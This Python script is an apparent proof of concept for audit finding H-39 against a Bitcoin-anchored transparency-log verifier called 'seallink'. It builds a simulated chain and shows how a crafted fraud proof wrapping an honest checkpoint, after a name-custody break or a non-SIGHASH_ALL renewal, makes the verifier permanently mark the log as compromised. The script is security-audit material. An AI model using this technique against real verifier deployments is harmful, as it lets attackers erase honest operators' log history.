#!/usr/bin/env python3
"""PoC for H-39 [HIGH] — Class I (Confirmed Spec + Impl Exploit):
Mode 4 cp_next_raw_hex weaponizes NAME_WRITER_UNVERIFIED / NAME_OWNER_MISMATCH
to defeat post-custody-break h_seg historical log isolation, retroactively wiping
100% of pre-theft 0x14 transparency log history with durable LOG_COMPROMISED
on unmodified bff37882.
"""
from __future__ import annotations

import copy
from typing import Any

import seallink_ref as sl
import seallink_verifier as sv

assert sv.jsonschema_available() is True, "Strict Draft 2020-12 jsonschema MUST be enabled"

GENESIS = "000000000062b72c5e2ceb45fbc8587e807c155b0da735e6483dfba2f0a9c770"


def _kp(seed: str) -> dict[str, Any]:
    sk = sl.deterministic_privkey(f"poc-H39:{seed}")
    pk33 = sl.compressed_pubkey(sk)
    return {
        "sk": sk,
        "pk33": pk33,
        "xonly": sl.xonly_pubkey(sk),
        "p2wpkh_spk": sl.compile_script_policy({"kind": "key", "pk": pk33})[0].hex(),
        "owner_pol": {"kind": "key", "pk": pk33},
    }


def _h32(label: str) -> str:
    return sl.sha256(f"poc-H39-h:{label}".encode("utf-8")).hex()


def _bh(h: int) -> str:
    return _h32(f"blk-{h}")


def _make_chain(tip_h: int = 750000, now: int = 1770000000) -> dict[str, Any]:
    blks = {_bh(h): h for h in range(tip_h - 3000, tip_h + 1)}
    btimes = {str(h): (now - 300) - (tip_h - h) * 600 for h in range(tip_h - 3000, tip_h + 1)}
    fund_k = _kp("funder")
    fund_txid = _h32("fund-tx")
    return {
        "network": "main",
        "genesis": GENESIS,
        "tip_height": tip_h,
        "tip_hash": _bh(tip_h),
        "tip_header_time": now - 60,
        "tip_first_sight": now - 30,
        "now": now,
        "clock_watermark": now - 100,
        "tip_median_time_past": now - 300,
        "credible_utc_interval": [now - 10, now + 10],
        "best_header_height": tip_h,
        "in_ibd": False,
        "txindex": True,
        "node_reachable": True,
        "observation_bracket": {
            "consistent": True,
            "start": {"height": tip_h, "hash": _bh(tip_h)},
            "end": {"height": tip_h, "hash": _bh(tip_h)},
        },
        "comparison_peers": [
            {"id": "p1", "height": tip_h, "hash_at_tip": _bh(tip_h), "healthy": True},
            {"id": "p2", "height": tip_h, "hash_at_tip": _bh(tip_h), "healthy": True},
        ],
        "blocks": blks,
        "block_times": btimes,
        "names": {},
        "txs": {
            fund_txid: {
                "block_hash": _bh(tip_h - 2999),
                "block_time": btimes[str(tip_h - 2999)],
                "confirmed_height": tip_h - 2999,
                "outputs": {"0": {"script_pubkey_hex": fund_k["p2wpkh_spk"], "value_sat": 1000000}},
            }
        },
        "_fund_txid": fund_txid,
        "_fund_k": fund_k,
    }


def _w_input(
    ch: dict[str, Any], prev_txid: str | None = None, prev_vout: int = 0, *, key_info: dict[str, Any] | None = None
) -> dict[str, Any]:
    ptx = prev_txid or ch["_fund_txid"]
    ki = key_info or ch["_fund_k"]
    return sv.make_segwit_input(
        ptx, prev_vout, sighash=0x01, witness_extra=[ki["pk33"]], prevout_script_pubkey_hex=ki["p2wpkh_spk"]
    )


def _add_tx(
    ch: dict[str, Any],
    txid: str,
    h: int,
    outputs: dict[str, Any],
    *,
    inputs: list[dict[str, Any]] | None = None,
    opreturn_hex: str | None = None,
) -> None:
    outs = copy.deepcopy(outputs)
    if opreturn_hex is not None and "0" not in outs:
        outs["0"] = {"script_pubkey_hex": opreturn_hex, "value_sat": 0}
    ch["txs"][txid] = {
        "block_hash": _bh(h),
        "block_time": ch["block_times"][str(h)],
        "confirmed_height": h,
        "inputs": inputs if inputs is not None else [_w_input(ch)],
        "outputs": outs,
    }


def _add_name(
    ch: dict[str, Any],
    name: str,
    reg: dict[str, Any],
    owner_pol: dict[str, Any],
    val_obj: dict[str, Any],
    *,
    first_h: int,
    upd_h: int,
    extra_updates: list[dict[str, Any]] | None = None,
) -> dict[str, Any]:
    rec = sv.make_name_history(
        name, reg, owner_pol, val_obj, first_height=first_h, update_height=upd_h, extra_updates=extra_updates
    )
    for u in rec["updates"]:
        uh = u.get("confirmed_height")
        if uh is not None:
            u["block_hash"] = _bh(uh)
            u["block_time"] = ch["block_times"][str(uh)]
    ch["names"][name] = rec
    return rec


def _clean_ch(ch: dict[str, Any]) -> sv.ChainView:
    return sv.ChainView({k: v for k, v in ch.items() if not k.startswith("_")})


def main() -> None:
    v = sv.Tier1Verifier(enabled_modules=sv.ALL_OPTIONAL_MODULES)
    ch = _make_chain(tip_h=750000)

    k_own, k_not, k_seal = _kp("honest-owner"), _kp("honest-notary"), _kp("honest-logseal")
    k_thief = _kp("thief-owner")
    n_reg = {"txid": _h32("notary-fu"), "vout": 0}
    iss_pin = {
        "name": "id/notary",
        "owner_policy": k_own["owner_pol"],
        "registration": n_reg,
        "role_policy": {"m": 1, "pks": [k_not["xonly"]]},
    }

    # Honest log L starts at log_root_height = 749000 (cp_1 at 749000, cp_2 at 749100).
    # At h_seg = 749200, a name thief steals id/notary via non-SIGHASH_ALL (custody_broken=True).
    # Before the honest operator notices, their automated daemon confirms ONE routine heartbeat cp_3 at h = 749205!
    gen_tx = _h32("log-gen-seal")
    _add_tx(ch, gen_tx, 748900, {"0": {"script_pubkey_hex": k_seal["p2wpkh_spk"], "value_sat": 1000}})
    gen_op = {"txid": gen_tx, "vout": 0}
    log_id = sl.compute_log_id("main", GENESIS, "notary", "id/notary", n_reg, gen_op)

    cp1_p = {
        "batch_count": 0,
        "batch_root": sl.EMPTY_BATCH_ROOT,
        "checkpoints_root": sl.EMPTY_CHECKPOINTS_ROOT,
        "cumulative_entries_count": 0,
        "denials_root": sl.SMT_EMPTY_ROOT,
        "genesis": GENESIS,
        "genesis_seal_outpoint": gen_op,
        "issuer": iss_pin,
        "log_id": log_id,
        "network": "main",
        "next_log_policy": k_seal["owner_pol"],
        "next_log_vout": 1,
        "prev_log_outpoint": gen_op,
        "role": "notary",
        "seq": 1,
        "terminal": False,
        "type": "seallink-log-checkpoint/1",
    }
    cp1 = sl.sign_envelope(cp1_p, [k_not["sk"]])
    cp1_tx = _h32("cp1-tx")
    ch["txs"][gen_tx]["outputs"]["0"]["spent_by_txid"] = cp1_tx
    _add_tx(
        ch, cp1_tx, 749000,
        {"1": {"script_pubkey_hex": k_seal["p2wpkh_spk"], "value_sat": 1000}},
        inputs=[_w_input(ch, gen_tx, 0, key_info=k_seal)],
        opreturn_hex=sl.encode_opreturn(0x14, sl.content_addr(cp1)).hex(),
    )

    c1_leaf = sl.ckpt_leaf(1, sl.checkpoint_state_id(cp1_p))
    cp2_p = {
        "batch_count": 0,
        "batch_root": sl.EMPTY_BATCH_ROOT,
        "checkpoints_root": sl.rfc9162_mth([c1_leaf]).hex(),
        "cumulative_entries_count": 0,
        "denials_root": sl.SMT_EMPTY_ROOT,
        "genesis": GENESIS,
        "genesis_seal_outpoint": gen_op,
        "issuer": iss_pin,
        "log_id": log_id,
        "network": "main",
        "next_log_policy": k_seal["owner_pol"],
        "next_log_vout": 1,
        "prev_checkpoint_id": sl.checkpoint_state_id(cp1_p),
        "prev_log_outpoint": {"txid": cp1_tx, "vout": 1},
        "role": "notary",
        "seq": 2,
        "terminal": False,
        "type": "seallink-log-checkpoint/1",
    }
    cp2 = sl.sign_envelope(cp2_p, [k_not["sk"]])
    cp2_tx = _h32("cp2-tx")
    ch["txs"][cp1_tx]["outputs"]["1"]["spent_by_txid"] = cp2_tx
    _add_tx(
        ch, cp2_tx, 749100,
        {"1": {"script_pubkey_hex": k_seal["p2wpkh_spk"], "value_sat": 1000}},
        inputs=[_w_input(ch, cp1_tx, 1, key_info=k_seal)],
        opreturn_hex=sl.encode_opreturn(0x14, sl.content_addr(cp2)).hex(),
    )

    c2_leaf = sl.ckpt_leaf(2, sl.checkpoint_state_id(cp2_p))
    cp3_p = {
        "batch_count": 0,
        "batch_root": sl.EMPTY_BATCH_ROOT,
        "checkpoints_root": sl.rfc9162_mth([c1_leaf, c2_leaf]).hex(),
        "cumulative_entries_count": 0,
        "denials_root": sl.SMT_EMPTY_ROOT,
        "genesis": GENESIS,
        "genesis_seal_outpoint": gen_op,
        "issuer": iss_pin,
        "log_id": log_id,
        "network": "main",
        "next_log_policy": k_seal["owner_pol"],
        "next_log_vout": 1,
        "prev_checkpoint_id": sl.checkpoint_state_id(cp2_p),
        "prev_log_outpoint": {"txid": cp2_tx, "vout": 1},
        "role": "notary",
        "seq": 3,
        "terminal": False,
        "type": "seallink-log-checkpoint/1",
    }
    cp3 = sl.sign_envelope(cp3_p, [k_not["sk"]])
    cp3_tx = _h32("cp3-tx")
    ch["txs"][cp2_tx]["outputs"]["1"]["spent_by_txid"] = cp3_tx
    _add_tx(
        ch, cp3_tx, 749205,
        {"1": {"script_pubkey_hex": k_seal["p2wpkh_spk"], "value_sat": 1000}},
        inputs=[_w_input(ch, cp2_tx, 1, key_info=k_seal)],
        opreturn_hex=sl.encode_opreturn(0x14, sl.content_addr(cp3)).hex(),
    )

    # First: NEGATIVE CONTROL (clean chain without custody break/non-SIGHASH_ALL update)
    ch_clean = copy.deepcopy(ch)
    _add_name(
        ch_clean, "id/notary", n_reg, k_own["owner_pol"], {"link": {"notary": k_not["xonly"]}},
        first_h=748000, upd_h=748100,
    )
    fraud_m4 = {
        "cp_next_raw_hex": sl.jcs_encode(cp3).hex(),
        "cp_next_txid": cp3_tx,
        "cp_prev": cp2,
        "cp_prev_txid": cp2_tx,
        "fraud_mode": "invalid_checkpoint_chain",
        "genesis": GENESIS,
        "genesis_seal_outpoint": gen_op,
        "log_id": log_id,
        "network": "main",
        "role": "notary",
        "type": "seallink-log-fraud/1",
    }
    j_nc = sv.FencedJournal(_h32("j-nc"), chain_scope=("main", GENESIS))
    r_nc = v.verify_log_fraud(fraud_m4, _clean_ch(ch_clean), journal=j_nc)
    assert (r_nc.verdict, r_nc.refusal_code) == ("REFUSE", "CHAIN_FRAME_INVALID"), r_nc
    assert len(j_nc.closures) == 0
    print("[PASS] H-39 Neg Control: Honest cp_3 on clean chain -> verify_log_fraud REFUSE CHAIN_FRAME_INVALID (0 closures)!")

    # Now add Scenario A: Thief breaks custody at h_seg = 749200 via non-SIGHASH_ALL transfer to k_thief
    # AND thief emits a post-break 0x0b(role="log_seal", h_c=749200) (which D23-FIX-07b properly blocks!).
    ch_theft = copy.deepcopy(ch)
    theft_tx = _h32("theft-tx-749200")
    thief_0x0b_tx = _h32("thief-0x0b-749210")
    thief_0x0b_obj = {
        "genesis": GENESIS,
        "h_c": 749200,
        "issuer": {"name": "id/notary", "registration": n_reg},
        "name_input": {"txid": theft_tx, "vout": 0},
        "role": "log_seal",
        "type": "seallink-credential-break/1",
    }
    thief_0x0b_hex = sl.encode_opreturn(0x0B, sl.signing_digest(thief_0x0b_obj).hex(), h_c=749200).hex()
    _add_name(
        ch_theft,
        "id/notary",
        n_reg,
        k_own["owner_pol"],
        {"link": {"notary": k_not["xonly"]}},
        first_h=748000,
        upd_h=748100,
        extra_updates=[
            {
                "txid": theft_tx,
                "confirmed_height": 749200,
                "owner_policy": k_thief["owner_pol"],
                "value": {"link": {"notary": k_not["xonly"]}},
                "sighash_bytes": [0x03],  # non-SIGHASH_ALL theft -> custody_broken = True at h_seg = 749200!
            },
            {
                "txid": thief_0x0b_tx,
                "confirmed_height": 749210,
                "owner_policy": k_thief["owner_pol"],
                "value": {"link": {"notary": k_not["xonly"]}},
                "opreturn_hex": thief_0x0b_hex,
            },
        ],
    )
    # Confirm D23-FIX-07b isolation holds BEFORE Mode 4 attack: pre-theft cp_2 (h=749100 < h_seg=749200) ADMITS!
    j_exp = sv.FencedJournal(_h32("j-exp"), chain_scope=("main", GENESIS))
    r_pre = v.verify_log_checkpoint(cp2, cp2_tx, _clean_ch(ch_theft), is_head=False, journal=j_exp)
    assert r_pre.verdict == "ADMIT", f"Pre-theft cp_2 should ADMIT before Mode 4 attack, got {r_pre}"

    # POSITIVE EXPLOIT (Scenario A — theft at h_seg=749200):
    # Attacker wraps the honest in-flight cp_3 (h=749205) as Mode 4 cp_next_raw_hex ->
    # verify_log_fraud CONVICTS L with durable LOG_COMPROMISED!
    r_exp = v.verify_log_fraud(fraud_m4, _clean_ch(ch_theft), journal=j_exp)
    assert r_exp.verdict == "ADMIT" and r_exp.details.get("closure_cause") == "LOG_COMPROMISED", r_exp
    assert j_exp.lookup_closure({"log_id": log_id, "role": "notary", "subject_kind": "log"}) is not None

    # Pre-theft historical cp_2 (h=749100 < h_seg=749200) is now PERMANENTLY WIPED (LOG_COMPROMISED)!
    r_wiped = v.verify_log_checkpoint(cp2, cp2_tx, _clean_ch(ch_theft), is_head=False, journal=j_exp)
    assert (r_wiped.verdict, r_wiped.refusal_code) == ("REFUSE", "LOG_COMPROMISED"), r_wiped
    print("[PASS] H-39 Exploit A (EXPLOIT): Post-theft Mode 4 cp_next_raw_hex on honest in-flight cp_3 CONVICTED L (LOG_COMPROMISED), wiping 100% of pre-theft log history!")

    # POSITIVE EXPLOIT (Scenario B — NO theft at all: accidental non-SIGHASH_ALL self-renewal keeping same owner_policy!):
    ch_self = copy.deepcopy(ch)
    _add_name(
        ch_self,
        "id/notary",
        n_reg,
        k_own["owner_pol"],
        {"link": {"notary": k_not["xonly"]}},
        first_h=748000,
        upd_h=748100,
        extra_updates=[
            {
                "txid": _h32("self-nonsighashall-749200"),
                "confirmed_height": 749200,
                "owner_policy": k_own["owner_pol"],  # SAME owner! Just non-SIGHASH_ALL wallet renewal!
                "value": {"link": {"notary": k_not["xonly"]}},
                "sighash_bytes": [0x81],  # SIGHASH_ALL|ANYONECANPAY -> NAME_WRITER_UNVERIFIED!
            },
        ],
    )
    j_self = sv.FencedJournal(_h32("j-self"), chain_scope=("main", GENESIS))
    r_self = v.verify_log_fraud(fraud_m4, _clean_ch(ch_self), journal=j_self)
    assert r_self.verdict == "ADMIT" and r_self.details.get("closure_cause") == "LOG_COMPROMISED", r_self
    print("[PASS] H-39 Exploit B (EXPLOIT): Even accidental non-SIGHASH_ALL self-renewal (same owner!) lets Mode 4 cp_next_raw_hex permanently convict honest L (LOG_COMPROMISED)!")
    print("ALL H-39 ASSERTIONS PASSED.")


if __name__ == "__main__":
    main()
